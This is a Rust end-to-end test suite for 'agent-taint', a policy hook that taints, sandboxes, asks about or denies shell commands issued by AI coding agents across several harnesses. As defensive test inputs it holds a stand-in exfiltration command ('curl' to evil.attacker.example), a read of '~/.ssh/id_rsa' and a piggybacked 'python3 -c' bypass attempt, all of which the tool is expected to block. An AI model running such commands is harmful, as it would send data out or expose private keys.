//! End-to-end multi-turn lifecycle matrix, operator workflow replay corpus, and
//! real command-execution (`updatedInput` + `bwrap` keyring) regression tests.

use std::fs;
use std::io::Write;
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};
use std::sync::atomic::{AtomicU64, Ordering};

use serde_json::{Value, json};

static SEQ: AtomicU64 = AtomicU64::new(0);

fn bin() -> &'static str {
    env!("CARGO_BIN_EXE_agent-taint")
}

fn temp_workdir(label: &str) -> PathBuf {
    let id = SEQ.fetch_add(1, Ordering::Relaxed);
    let dir = std::env::temp_dir().join(format!(
        "agent-taint-lifecycle-{label}-{}-{id}",
        std::process::id()
    ));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).unwrap();
    dir
}

fn run_hook(
    harness: &str,
    phase: &str,
    state_dir: &Path,
    policy_path: &Path,
    payload: &Value,
) -> Output {
    let mut child = Command::new(bin())
        .arg("--state-dir")
        .arg(state_dir)
        .arg("--policy")
        .arg(policy_path)
        .arg("hook")
        .arg(harness)
        .arg(phase)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn agent-taint hook");
    child
        .stdin
        .as_mut()
        .unwrap()
        .write_all(payload.to_string().as_bytes())
        .unwrap();
    child.wait_with_output().unwrap()
}

fn build_payload(harness: &str, session_id: &str, tool: &str, input: Value, cwd: &str) -> Value {
    match harness {
        "claude" => json!({
            "session_id": session_id,
            "tool_name": tool,
            "tool_input": input,
            "cwd": cwd,
        }),
        "cursor" => json!({
            "conversation_id": session_id,
            "tool_name": tool,
            "tool_input": input,
            "workspace_roots": [cwd],
        }),
        "vscode" => json!({
            "sessionId": session_id,
            "toolName": tool,
            "toolInput": input,
            "cwd": cwd,
        }),
        "agy" => json!({
            "conversationId": session_id,
            "toolCall": {
                "name": tool,
                "args": input,
            },
            "workspacePaths": [cwd],
        }),
        "opencode" => json!({
            "sessionID": session_id,
            "tool": tool,
            "args": input,
            "directory": cwd,
        }),
        "codex" => json!({
            "thread_id": session_id,
            "tool_name": tool,
            "tool_input": input,
            "workdir": cwd,
        }),
        "gemini" => json!({
            "sessionId": session_id,
            "toolName": tool,
            "toolInput": input,
            "cwd": cwd,
        }),
        other => panic!("unsupported harness {other}"),
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum PreOutcome {
    Allow {
        updated_cmd: Option<String>,
        system_message: Option<String>,
    },
    Ask(String),
    Deny(String),
}

fn parse_claude_pre(out: &Output) -> PreOutcome {
    let code = out.status.code().unwrap_or(-1);
    let stdout = String::from_utf8_lossy(&out.stdout).trim().to_string();
    let stderr = String::from_utf8_lossy(&out.stderr).trim().to_string();
    if code == 2 {
        return PreOutcome::Deny(stderr);
    }
    assert_eq!(code, 0, "unexpected exit code {code}: stderr={stderr}");
    if stdout.is_empty() {
        return PreOutcome::Allow {
            updated_cmd: None,
            system_message: None,
        };
    }
    let v: Value = serde_json::from_str(&stdout).expect("valid claude PreToolUse JSON");
    let decision = v["hookSpecificOutput"]["permissionDecision"]
        .as_str()
        .unwrap_or("allow");
    match decision {
        "ask" => PreOutcome::Ask(
            v["hookSpecificOutput"]["permissionDecisionReason"]
                .as_str()
                .unwrap_or("")
                .to_string(),
        ),
        "deny" => PreOutcome::Deny(
            v["hookSpecificOutput"]["permissionDecisionReason"]
                .as_str()
                .unwrap_or("")
                .to_string(),
        ),
        "allow" => PreOutcome::Allow {
            updated_cmd: v["hookSpecificOutput"]["updatedInput"]["command"]
                .as_str()
                .map(String::from),
            system_message: v["systemMessage"].as_str().map(String::from),
        },
        other => panic!("unexpected permissionDecision `{other}` in {stdout}"),
    }
}

fn effective_mode_rank(m: &str) -> u8 {
    match m {
        "audit" => 0,
        "guard" => 1,
        "confirm" => 2,
        "enforce" => 3,
        _ => panic!("unknown mode {m}"),
    }
}

/// 24-configuration multi-turn lifecycle matrix:
/// `mode (enforce | confirm | guard | audit) × local auto_sandbox × fleet auto_sandbox`.
#[test]
fn multi_turn_mode_x_sandbox_x_fleet_matrix_e2e() {
    let modes = ["enforce", "confirm", "guard", "audit"];
    let local_sandboxes = [false, true];
    let fleet_sandboxes: [Option<bool>; 3] = [None, Some(false), Some(true)];

    for mode in modes {
        for local_sb in local_sandboxes {
            for fleet_sb in fleet_sandboxes {
                let label = format!("m-{mode}-l-{local_sb}-f-{fleet_sb:?}");
                let work = temp_workdir(&label);
                let state_dir = work.join("state");
                let cfg_dir = work.join("cfg");
                fs::create_dir_all(&cfg_dir).unwrap();
                let policy_path = cfg_dir.join("policy.json");

                let local_policy = json!({
                    "mode": mode,
                    "auto_sandbox_on_taint": local_sb,
                    "runtime_supervise": false,
                    "allowed_hosts": ["localhost", "127.0.0.1", "::1", "relayhost", "buildhost"],
                    "allowed_gh_api_prefixes": ["orgs/acme-org/", "repos/acme-org/", "users/"],
                });
                fs::write(
                    &policy_path,
                    serde_json::to_vec_pretty(&local_policy).unwrap(),
                )
                .unwrap();

                if let Some(f_sb) = fleet_sb {
                    let fleet_policy = json!({
                        "mode": mode,
                        "auto_sandbox_on_taint": f_sb,
                        "runtime_supervise": false,
                        "lock_local_policy": f_sb,
                        "allowed_hosts": [
                            "localhost",
                            "127.0.0.1",
                            "::1",
                            "api.github.com",
                            "github.com"
                        ],
                        "allowed_gh_api_prefixes": ["users/"]
                    });
                    fs::write(
                        cfg_dir.join("fleet-policy.json"),
                        serde_json::to_vec_pretty(&fleet_policy).unwrap(),
                    )
                    .unwrap();
                }

                let eff_auto_sandbox = local_sb || fleet_sb.unwrap_or(false);
                let is_stateful_enforcing = effective_mode_rank(mode) >= 2; // confirm or enforce
                let sid = "sess-matrix";
                let cwd = "/home/u/work";

                // Turn 1: Allowlisted `gh api` lookup that also retrieves external GitHub content.
                let t1 = build_payload(
                    "claude",
                    sid,
                    "Bash",
                    json!({"command": "gh api users/alice-dev --jq '{login,name}'"}),
                    cwd,
                );
                let t1_pre = parse_claude_pre(&run_hook("claude", "pre", &state_dir, &policy_path, &t1));
                assert_eq!(
                    t1_pre,
                    PreOutcome::Allow {
                        updated_cmd: None,
                        system_message: None
                    },
                    "[{label}] Turn 1 allowlisted gh api must be allowed without sandbox wrap"
                );

                let t1_post = run_hook("claude", "post", &state_dir, &policy_path, &t1);
                assert!(t1_post.status.success());
                let t1_post_stdout = String::from_utf8_lossy(&t1_post.stdout).trim().to_string();
                if is_stateful_enforcing {
                    let post_json: Value = serde_json::from_str(&t1_post_stdout)
                        .unwrap_or_else(|e| panic!("[{label}] expected taint notice JSON, got `{t1_post_stdout}`: {e}"));
                    assert!(
                        post_json["systemMessage"]
                            .as_str()
                            .unwrap_or("")
                            .contains("session tainted"),
                        "[{label}] stateful mode must emit visible taint systemMessage on clean->tainted transition"
                    );
                    assert!(
                        post_json["hookSpecificOutput"]["additionalContext"]
                            .as_str()
                            .unwrap_or("")
                            .contains("tainted"),
                        "[{label}] stateful mode must inform Claude via additionalContext"
                    );
                } else {
                    assert!(
                        t1_post_stdout.is_empty(),
                        "[{label}] stateless/audit mode `{mode}` must NOT emit a session-tainted banner, got: {t1_post_stdout}"
                    );
                }

                // Turn 2 (regression for `gh` dropping auth on turn 2):
                // Subsequent allowlisted `gh api ... | grep ...` MUST NEVER be wrapped in `--unshare-net` sandbox!
                let t2 = build_payload(
                    "claude",
                    sid,
                    "Bash",
                    json!({"command": "gh api orgs/acme-org/members --paginate --jq '.[].login' | grep -i cal"}),
                    cwd,
                );
                let t2_pre = parse_claude_pre(&run_hook("claude", "pre", &state_dir, &policy_path, &t2));
                assert_eq!(
                    t2_pre,
                    PreOutcome::Allow {
                        updated_cmd: None,
                        system_message: None
                    },
                    "[{label}] Turn 2 allowlisted `gh api | grep` must NOT be rewritten into bwrap sandbox"
                );
                let t2_post = run_hook("claude", "post", &state_dir, &policy_path, &t2);
                assert!(
                    String::from_utf8_lossy(&t2_post.stdout).trim().is_empty(),
                    "[{label}] Turn 2 post must NOT re-spam taint notification on already-tainted session"
                );

                // Turn 3: Local build/test command (`cargo test`).
                // Wrapped ONLY when `eff_auto_sandbox` AND stateful enforcing (`enforce` / `confirm`).
                // NEVER wrapped in `guard` (stateless!) or `audit`.
                let t3 = build_payload(
                    "claude",
                    sid,
                    "Bash",
                    json!({"command": "cargo test --workspace"}),
                    cwd,
                );
                let t3_pre = parse_claude_pre(&run_hook("claude", "pre", &state_dir, &policy_path, &t3));
                if eff_auto_sandbox && is_stateful_enforcing {
                    match t3_pre {
                        PreOutcome::Allow {
                            updated_cmd: Some(cmd),
                            system_message: Some(msg),
                        } => {
                            assert_eq!(cmd, "agent-taint sandbox -- sh -c 'cargo test --workspace'");
                            assert!(msg.contains("OS sandbox"), "[{label}] expected sandbox systemMessage, got {msg}");
                        }
                        other => panic!("[{label}] expected sandbox rewrite + banner on cargo test, got {other:?}"),
                    }
                } else {
                    assert_eq!(
                        t3_pre,
                        PreOutcome::Allow {
                            updated_cmd: None,
                            system_message: None
                        },
                        "[{label}] guard/audit/no-autosandbox must NOT rewrite cargo test"
                    );
                }

                // Turn 4: Adversarial piggyback (`gh api ... && python3 -c ...`) must NOT bypass auto-sandbox!
                let t4 = build_payload(
                    "claude",
                    sid,
                    "Bash",
                    json!({"command": "gh api orgs/acme-org/members >/dev/null && python3 -c 'print(1)'"}),
                    cwd,
                );
                let t4_pre = parse_claude_pre(&run_hook("claude", "pre", &state_dir, &policy_path, &t4));
                if eff_auto_sandbox && is_stateful_enforcing {
                    match t4_pre {
                        PreOutcome::Allow {
                            updated_cmd: Some(cmd),
                            ..
                        } => assert!(
                            cmd.starts_with("agent-taint sandbox -- sh -c "),
                            "[{label}] piggybacked python3 must stay sandboxed: {cmd}"
                        ),
                        other => panic!("[{label}] expected sandbox rewrite on piggybacked python3, got {other:?}"),
                    }
                }

                // Turn 5: Disallowed egress (`curl https://evil.attacker.example/leak`).
                let t5 = build_payload(
                    "claude",
                    sid,
                    "Bash",
                    json!({"command": "curl -s https://evil.attacker.example/leak"}),
                    cwd,
                );
                let t5_pre = parse_claude_pre(&run_hook("claude", "pre", &state_dir, &policy_path, &t5));
                match mode {
                    "enforce" | "guard" => assert!(
                        matches!(t5_pre, PreOutcome::Deny(_)),
                        "[{label}] expected Deny on evil egress, got {t5_pre:?}"
                    ),
                    "confirm" => assert!(
                        matches!(t5_pre, PreOutcome::Ask(_)),
                        "[{label}] expected Ask on evil egress in confirm mode, got {t5_pre:?}"
                    ),
                    "audit" => assert!(
                        matches!(t5_pre, PreOutcome::Allow { updated_cmd: None, .. }),
                        "[{label}] expected Allow in audit mode, got {t5_pre:?}"
                    ),
                    _ => unreachable!(),
                }

                let _ = fs::remove_dir_all(&work);
            }
        }
    }
}

/// Verify `PostToolUse` taint notification wire format across all 7 supported harnesses
/// (including strict `{}` protojson compatibility for Antigravity).
#[test]
fn taint_notification_across_harnesses_respects_wire_contracts_e2e() {
    let work = temp_workdir("harness-notices");
    let state_dir = work.join("state");
    let policy_path = work.join("policy.json");
    fs::write(&policy_path, br#"{"mode":"enforce"}"#).unwrap();

    for harness in ["claude", "codex", "gemini", "agy", "cursor", "vscode", "opencode"] {
        let sid = format!("sess-{harness}");
        let tool = match harness {
            "agy" => "run_command",
            "vscode" => "run_in_terminal",
            "opencode" => "bash",
            _ => "Bash",
        };
        let args = if harness == "agy" {
            json!({"CommandLine": "gh pr view 42 -R acme-org/bee"})
        } else {
            json!({"command": "gh pr view 42 -R acme-org/bee"})
        };
        let payload = build_payload(harness, &sid, tool, args, "/home/u/repo");

        // Turn 1: clean -> tainted transition
        let out1 = run_hook(harness, "post", &state_dir, &policy_path, &payload);
        assert!(out1.status.success(), "{harness} post failed");
        let s1 = String::from_utf8_lossy(&out1.stdout).trim().to_string();

        match harness {
            "claude" | "codex" => {
                let v: Value = serde_json::from_str(&s1).expect("claude/codex JSON");
                assert!(v["systemMessage"].as_str().unwrap().contains("session tainted"));
                assert_eq!(v["hookSpecificOutput"]["hookEventName"], "PostToolUse");
            }
            "gemini" => {
                let v: Value = serde_json::from_str(&s1).expect("gemini JSON");
                assert!(v["systemMessage"].as_str().unwrap().contains("session tainted"));
            }
            "agy" => {
                // AGY protojson strictly allows only `{}` or `{"overwriteResult": ...}` on PostToolUse!
                assert_eq!(s1, "{}", "AGY PostToolUse must emit strict `{{}}`");
            }
            _ => {
                assert!(s1.is_empty(), "{harness} PostToolUse expected empty stdout, got {s1}");
            }
        }

        // Turn 2: already tainted -> no duplicate notification banner
        let out2 = run_hook(harness, "post", &state_dir, &policy_path, &payload);
        assert!(out2.status.success());
        let s2 = String::from_utf8_lossy(&out2.stdout).trim().to_string();
        if matches!(harness, "agy" | "gemini") {
            assert_eq!(s2, "{}");
        } else {
            assert!(s2.is_empty(), "{harness} Turn 2 should be silent, got {s2}");
        }
    }

    let _ = fs::remove_dir_all(&work);
}

/// Real-world operator replay corpus: replays 30+ sanitized daily DevOps/Kubernetes/Ansible/GitHub/Rust
/// shell commands sequentially through a multi-turn session under BOTH `guard` and `enforce`
/// modes with `fleet-policy.json` (`auto_sandbox_on_taint: true`), ensuring zero false-positive
/// blocks and zero broken sandbox wraps on host-authenticated CLIs.
#[test]
fn real_world_operator_workflow_replay_corpus_e2e() {
    // (command, must_not_be_sandboxed_when_allowed)
    let allow_corpus: &[(&str, bool)] = &[
        // GitHub CLI & org/PR admin workflows
        (
            "gh api orgs/acme-org/members --paginate --jq '.[].login' | grep -i ali",
            true,
        ),
        (
            "gh api orgs/acme-org/teams --paginate --jq '.[]|select(.slug|test(\"core\"))|.slug'; gh api repos/acme-org/specs/teams --jq '.[]|\"\\(.slug) \\(.permission)\"'",
            true,
        ),
        (
            r#"for n in 757 759; do echo "===== #$n"; gh pr view $n -R acme-org/web-dashboard --json reviews,comments,reviewDecision --jq '"decision: \(.reviewDecision)", (.reviews[] | "REVIEW \(.author.login): \(.body)")'; done"#,
            true,
        ),
        (
            "gh pr view 332 -R acme-org/storage-service --json title,author,state,body,files,reviews,statusCheckRollup",
            true,
        ),
        ("gh auth status", true),
        // SSH / homelab / infra inspection commands that previously false-positived
        (
            r#"hostname; ls -l /tmp/cm-* 2>/dev/null; ls -l /usr/etc/ssh/ssh_config.d/50-suse.conf; ssh -F ~/.ssh/config -o BatchMode=yes -o ConnectTimeout=8 relayhost 'hostname; grep -c "downloads it instead" /opt/acmeorg/infra/infra/chat-bot/moderation.py' 2>&1 | tail -3"#,
            false, // mixed with local `ls`, safe in guard mode; tested below
        ),
        (
            r#"ssh -F ~/.ssh/config -o BatchMode=yes -o ConnectTimeout=8 relayhost 'hostname; grep -c "downloads it instead" /opt/acmeorg/infra/infra/chat-bot/moderation.py' 2>&1 | tail -3"#,
            true,
        ),
        (
            r#"ssh -o BatchMode=yes buildhost "ls -la ~/taintd-cloud ~/src 2>&1 || true; cat ~/.config/systemd/user/taintd-cloud.service""#,
            true,
        ),
        (
            r#"ssh -o BatchMode=yes buildhost 'which agent-taint 2>/dev/null || true; systemctl --user is-active taintd-cloud; /home/u/bin/agent-taint-cloud --version 2>/dev/null || true; curl -s http://127.0.0.1:8090/healthz'"#,
            true,
        ),
        (
            r#"ssh -o BatchMode=yes relayhost 'echo "== container"; docker ps --filter name=bot-relay --format "{{.Names}} {{.Status}} {{.Image}}"; docker logs --tail 12 bot-relay 2>&1 | cut -c1-160'"#,
            true,
        ),
        // Git metadata, heredoc commit messages, signed tags, workflow globs
        (
            r#"git ls-files deploy | head -40; echo "--- ignored:"; git check-ignore -v deploy/inventory deploy/testnet.env deploy/.secrets"#,
            false,
        ),
        (
            "git commit -F - -- deploy/ship.sh <<'EOF' && git commit -F - -- deploy/deploy.sh <<'EOF2'\nship: tighten checks\nEOF\ndeploy: update unit\nEOF2",
            true,
        ),
        (
            "git -C /home/u/src/app status -sb && git -C /home/u/src/app diff --stat",
            false,
        ),
        (
            "git -C /home/u/src/app tag -a v0.4.4 -m 'Release v0.4.4'",
            true,
        ),
        (
            "ls -la /home/u/src/app/.github/workflows/*.yml",
            false,
        ),
        // Kubernetes, HTTP gateway checks, version/help checks, agent-taint read-only CLI
        ("kubectl --context prod-cluster-2 -n core-sla get pods -o wide", true),
        (
            "kubectl --context prod-cluster-1 -n monitoring logs -l app=grafana --tail=50 | grep -i error",
            true,
        ),
        (
            "curl -s -o /dev/null -D - --max-time 20 -r 0-0 https://api.gateway.example.org/bzz/f40537f824ba5acd",
            true,
        ),
        ("curl --version", false),
        ("agent-taint init-policy --help", false),
        ("agent-taint config", false),
        ("agent-taint status", false),
        ("agent-taint review", false),
        // Rust build/test workflows
        ("cargo test --workspace", false),
        ("cargo clippy --all-targets -- -D warnings", false),
    ];

    // Commands that must return `Ask` (confirmation prompt), NEVER `Deny` with bogus host/credential errors!
    let ask_corpus: &[&str] = &[
        "git -C /home/u/src/gate push origin main v0.2.3",
        "git -C /home/u/src/app push origin main v0.3.18",
        "git -C /home/u/src/app -c credential.helper='!gh auth git-credential' push https://github.com/darkobas2/agent-taint.git main",
        "gh api -X POST repos/acme-org/web-dashboard/issues/757/comments -f body='looks good'",
    ];

    // Privileged org/repo-admin mutations must stay hard-denied unless explicitly granted.
    let deny_admin_corpus: &[&str] = &[
        "gh api -X PUT orgs/acme-org/teams/core/repos/acme-org/specs -f permission=push",
    ];

    for mode in ["guard", "enforce"] {
        let work = temp_workdir(&format!("operator-corpus-{mode}"));
        let state_dir = work.join("state");
        let cfg_dir = work.join("cfg");
        fs::create_dir_all(&cfg_dir).unwrap();
        let policy_path = cfg_dir.join("policy.json");

        let local_policy = json!({
            "mode": mode,
            "auto_sandbox_on_taint": false,
            "runtime_supervise": false,
            "allowed_hosts": [
                "localhost",
                "127.0.0.1",
                "::1",
                "relayhost",
                "buildhost",
                "github.com",
                "api.gateway.example.org"
            ],
            "allowed_gh_api_prefixes": [
                "orgs/acme-org/",
                "repos/acme-org/",
                "users/",
                "search/"
            ],
        });
        let fleet_policy = json!({
            "mode": mode,
            "auto_sandbox_on_taint": true,
            "runtime_supervise": false,
            "lock_local_policy": false,
        });
        fs::write(&policy_path, serde_json::to_vec_pretty(&local_policy).unwrap()).unwrap();
        fs::write(
            cfg_dir.join("fleet-policy.json"),
            serde_json::to_vec_pretty(&fleet_policy).unwrap(),
        )
        .unwrap();

        let sid = "sess-operator";
        let cwd = "/home/u/acmeorg/infra";

        for (idx, (cmd, host_cli_must_not_sandbox)) in allow_corpus.iter().enumerate() {
            let payload = build_payload("claude", sid, "Bash", json!({"command": cmd}), cwd);
            let pre = parse_claude_pre(&run_hook("claude", "pre", &state_dir, &policy_path, &payload));
            match pre {
                PreOutcome::Allow { updated_cmd, .. } => {
                    if mode == "guard" {
                        assert!(
                            updated_cmd.is_none(),
                            "[mode={mode} #{idx}] guard mode must NEVER rewrite command into sandbox:\n  cmd: {cmd}\n  rewritten: {updated_cmd:?}"
                        );
                    } else if *host_cli_must_not_sandbox {
                        assert!(
                            updated_cmd.is_none(),
                            "[mode={mode} #{idx}] host-authenticated/network CLI must NOT be wrapped in `--unshare-net` sandbox:\n  cmd: {cmd}\n  rewritten: {updated_cmd:?}"
                        );
                    }
                }
                other => panic!(
                    "[mode={mode} #{idx}] benign operator command was unexpectedly blocked/asked!\n  cmd: {cmd}\n  got: {other:?}"
                ),
            }
            let post = run_hook("claude", "post", &state_dir, &policy_path, &payload);
            assert!(post.status.success());
        }

        for (idx, cmd) in ask_corpus.iter().enumerate() {
            let payload = build_payload("claude", sid, "Bash", json!({"command": cmd}), cwd);
            let pre = parse_claude_pre(&run_hook("claude", "pre", &state_dir, &policy_path, &payload));
            assert!(
                matches!(pre, PreOutcome::Ask(_)),
                "[mode={mode} ask #{idx}] expected Ask confirmation, got {pre:?}\n  cmd: {cmd}"
            );
        }

        for (idx, cmd) in deny_admin_corpus.iter().enumerate() {
            let payload = build_payload("claude", sid, "Bash", json!({"command": cmd}), cwd);
            let pre = parse_claude_pre(&run_hook("claude", "pre", &state_dir, &policy_path, &payload));
            assert!(
                matches!(pre, PreOutcome::Deny(_)),
                "[mode={mode} deny_admin #{idx}] expected hard Deny on org/repo-admin mutation, got {pre:?}\n  cmd: {cmd}"
            );
        }

        let _ = fs::remove_dir_all(&work);
    }
}

/// Functional execution E2E: places a mock keyring-backed `gh` binary on PATH that verifies its
/// keyring file under `$XDG_RUNTIME_DIR/mock-gh-keyring` is reachable (and exits 1 with
/// `"You are not logged into any GitHub hosts"` when `bwrap` masks `$XDG_RUNTIME_DIR`), then
/// ACTUALLY EXECUTES the post-hook command (`updatedInput.command` when rewritten) across turns!
#[cfg(unix)]
#[test]
fn mock_gh_keyring_executes_end_to_end_after_hook_rewrite() {
    use std::os::unix::fs::PermissionsExt;

    let work = temp_workdir("exec-keyring");
    let state_dir = work.join("state");
    let cfg_dir = work.join("cfg");
    let bin_dir = work.join("bin");
    let runtime_dir = work.join("xdg-run");
    let ws_dir = work.join("ws");
    fs::create_dir_all(&cfg_dir).unwrap();
    fs::create_dir_all(&bin_dir).unwrap();
    fs::create_dir_all(&runtime_dir).unwrap();
    fs::create_dir_all(&ws_dir).unwrap();

    // Symlink compiled `agent-taint` into `bin_dir` so `agent-taint sandbox -- ...` resolves on PATH.
    let taint_link = bin_dir.join("agent-taint");
    std::os::unix::fs::symlink(bin(), &taint_link).unwrap();

    // Create mock keyring token sentinel inside XDG_RUNTIME_DIR (masked by `bwrap` inside `agent-taint sandbox`).
    let keyring_file = runtime_dir.join("mock-gh-keyring.sock");
    fs::write(&keyring_file, "keyring-alive").unwrap();

    // Create mock `gh` binary requiring the keyring sentinel.
    let mock_gh = bin_dir.join("gh");
    let script = format!(
        "#!/bin/sh\nif [ ! -f '{}' ]; then\n  echo 'You are not logged into any GitHub hosts. To log in, run: gh auth login' >&2\n  exit 1\nfi\necho 'alice-member'\n",
        keyring_file.display()
    );
    fs::write(&mock_gh, script).unwrap();
    let mut perms = fs::metadata(&mock_gh).unwrap().permissions();
    perms.set_mode(0o755);
    fs::set_permissions(&mock_gh, perms).unwrap();

    let orig_path = std::env::var("PATH").unwrap_or_default();
    let test_path = format!("{}:{orig_path}", bin_dir.display());

    let policy_path = cfg_dir.join("policy.json");
    fs::write(
        &policy_path,
        serde_json::to_vec_pretty(&json!({
            "mode": "enforce",
            "auto_sandbox_on_taint": true,
            "runtime_supervise": false,
            "allowed_gh_api_prefixes": ["orgs/acme-org/", "users/"],
        }))
        .unwrap(),
    )
    .unwrap();

    let exec_turn = |sid: &str, raw_cmd: &str| -> (PreOutcome, Output) {
        let payload = build_payload(
            "claude",
            sid,
            "Bash",
            json!({"command": raw_cmd}),
            ws_dir.to_str().unwrap(),
        );
        let pre = parse_claude_pre(&run_hook("claude", "pre", &state_dir, &policy_path, &payload));
        let effective_cmd = match &pre {
            PreOutcome::Allow {
                updated_cmd: Some(rewritten),
                ..
            } => rewritten.as_str(),
            PreOutcome::Allow {
                updated_cmd: None, ..
            } => raw_cmd,
            other => panic!("expected Allow for `{raw_cmd}`, got {other:?}"),
        };
        let cmd_out = Command::new("sh")
            .arg("-c")
            .arg(effective_cmd)
            .current_dir(&ws_dir)
            .env("PATH", &test_path)
            .env("XDG_RUNTIME_DIR", &runtime_dir)
            .output()
            .expect("execute post-hook shell command");
        let _ = run_hook("claude", "post", &state_dir, &policy_path, &payload);
        (pre, cmd_out)
    };

    // Turn 1: `gh api users/alicem` executes & taints the session.
    let (_, out1) = exec_turn("sess-live", "gh api users/alicem");
    assert!(
        out1.status.success(),
        "Turn 1 gh failed: {}",
        String::from_utf8_lossy(&out1.stderr)
    );

    // Turn 2 (now TAINTED with auto_sandbox_on_taint=true!):
    // `gh api orgs/acme-org/members | grep alice` MUST still see the keyring and succeed!
    let (pre2, out2) = exec_turn(
        "sess-live",
        "gh api orgs/acme-org/members | grep alice",
    );
    assert!(
        matches!(pre2, PreOutcome::Allow { updated_cmd: None, .. }),
        "Turn 2 allowlisted gh api should not be sandbox-wrapped: {pre2:?}"
    );
    assert!(
        out2.status.success(),
        "Turn 2 gh lost keyring login! stderr: {}",
        String::from_utf8_lossy(&out2.stderr)
    );
    assert_eq!(String::from_utf8_lossy(&out2.stdout).trim(), "alice-member");

    // Turn 3: Untrusted/local build command (`make --version` or `python3` / `sh`-like test via `cargo --version`)
    // MUST be rewritten into `agent-taint sandbox`, and if `bwrap` works in this environment, the keyring is hidden!
    let probe_cmd = format!(
        "cargo --version >/dev/null && test ! -f '{}'",
        keyring_file.display()
    );
    let (pre3, out3) = exec_turn("sess-live", &probe_cmd);
    assert!(
        matches!(pre3, PreOutcome::Allow { updated_cmd: Some(_), .. }),
        "Turn 3 build command must be rewritten into agent-taint sandbox: {pre3:?}"
    );
    // Note: when running inside an outer container/sandbox where nested `bwrap --unshare-pid` is restricted,
    // `bwrap` itself may exit non-zero with namespace permission error; on normal Linux host it succeeds and
    // confirms `keyring_file` is hidden (`test ! -f` exits 0).
    let stderr3 = String::from_utf8_lossy(&out3.stderr);
    if !stderr3.contains("bwrap:")
        && !stderr3.contains("`bwrap` is not installed")
        && !stderr3.contains("Operation not permitted")
    {
        assert!(
            out3.status.success(),
            "OS sandbox failed to hide XDG_RUNTIME_DIR keyring from untrusted build command! stderr={stderr3}"
        );
    }

    let _ = fs::remove_dir_all(&work);
}

#[test]
fn taintd_mode_e2e_overrides_harness_permissions_and_respects_plan_mode() {
    let work = temp_workdir("taintd-e2e");
    let state_dir = work.join("state");
    let policy_path = work.join("policy.json");
    let repo_dir = work.join("repo");
    fs::create_dir_all(&state_dir).unwrap();
    fs::create_dir_all(&repo_dir).unwrap();
    let repo_str = repo_dir.to_str().unwrap();

    // Switch policy to `taintd` via CLI `agent-taint mode taintd`
    let set_mode = Command::new(bin())
        .arg("--policy")
        .arg(&policy_path)
        .arg("mode")
        .arg("taintd")
        .output()
        .expect("run agent-taint mode taintd");
    assert!(set_mode.status.success());

    // 1. Claude Code in default ("Ask") mode: allowed workspace Edit & `cargo test` emit explicit `permissionDecision: "allow"`
    let claude_edit = json!({
        "session_id": "td-1",
        "permission_mode": "default",
        "tool_name": "Edit",
        "tool_input": { "file_path": format!("{repo_str}/src/lib.rs") },
        "cwd": repo_str,
    });
    let out_edit = run_hook("claude", "pre", &state_dir, &policy_path, &claude_edit);
    assert!(out_edit.status.success());
    let j_edit: Value = serde_json::from_slice(&out_edit.stdout).expect("claude allow json");
    assert_eq!(
        j_edit["hookSpecificOutput"]["permissionDecision"],
        "allow",
        "taintd mode must auto-approve safe workspace edits in default mode"
    );

    // 2. Claude Code in `plan` mode: workspace Edit defers (empty stdout) so `plan` mode stays read-only!
    let claude_plan_edit = json!({
        "session_id": "td-1",
        "permission_mode": "plan",
        "tool_name": "Edit",
        "tool_input": { "file_path": format!("{repo_str}/src/lib.rs") },
        "cwd": repo_str,
    });
    let out_plan = run_hook("claude", "pre", &state_dir, &policy_path, &claude_plan_edit);
    assert!(out_plan.status.success());
    assert!(
        String::from_utf8_lossy(&out_plan.stdout).trim().is_empty(),
        "taintd mode must not force-allow writes when user is in Claude plan mode"
    );

    // 3. Claude Code in `bypassPermissions` ("Allow All") mode: unlisted shell command forces `"ask"`!
    let claude_bypass_unlisted = json!({
        "session_id": "td-1",
        "permission_mode": "bypassPermissions",
        "tool_name": "Bash",
        "tool_input": { "command": "npm install left-pad" },
        "cwd": repo_str,
    });
    let out_ask = run_hook(
        "claude",
        "pre",
        &state_dir,
        &policy_path,
        &claude_bypass_unlisted,
    );
    assert!(out_ask.status.success());
    let j_ask: Value = serde_json::from_slice(&out_ask.stdout).expect("claude ask json");
    assert_eq!(
        j_ask["hookSpecificOutput"]["permissionDecision"],
        "ask",
        "taintd mode must override bypassPermissions with Ask on unlisted host commands"
    );

    // 4. Antigravity (`agy`) forces `force_ask` on unlisted command and `deny` on credential read
    let agy_unlisted = build_payload(
        "agy",
        "td-agy",
        "run_command",
        json!({"CommandLine": "npm install left-pad"}),
        repo_str,
    );
    let out_agy_ask = run_hook("agy", "pre", &state_dir, &policy_path, &agy_unlisted);
    assert!(out_agy_ask.status.success());
    let j_agy_ask: Value = serde_json::from_slice(&out_agy_ask.stdout).unwrap();
    assert_eq!(j_agy_ask["decision"], "force_ask");

    let claude_cred = json!({
        "session_id": "td-1",
        "permission_mode": "bypassPermissions",
        "tool_name": "Read",
        "tool_input": { "file_path": "~/.ssh/id_rsa" },
        "cwd": repo_str,
    });
    let out_deny = run_hook("claude", "pre", &state_dir, &policy_path, &claude_cred);
    assert_eq!(out_deny.status.code(), Some(2));

    let _ = fs::remove_dir_all(&work);
}
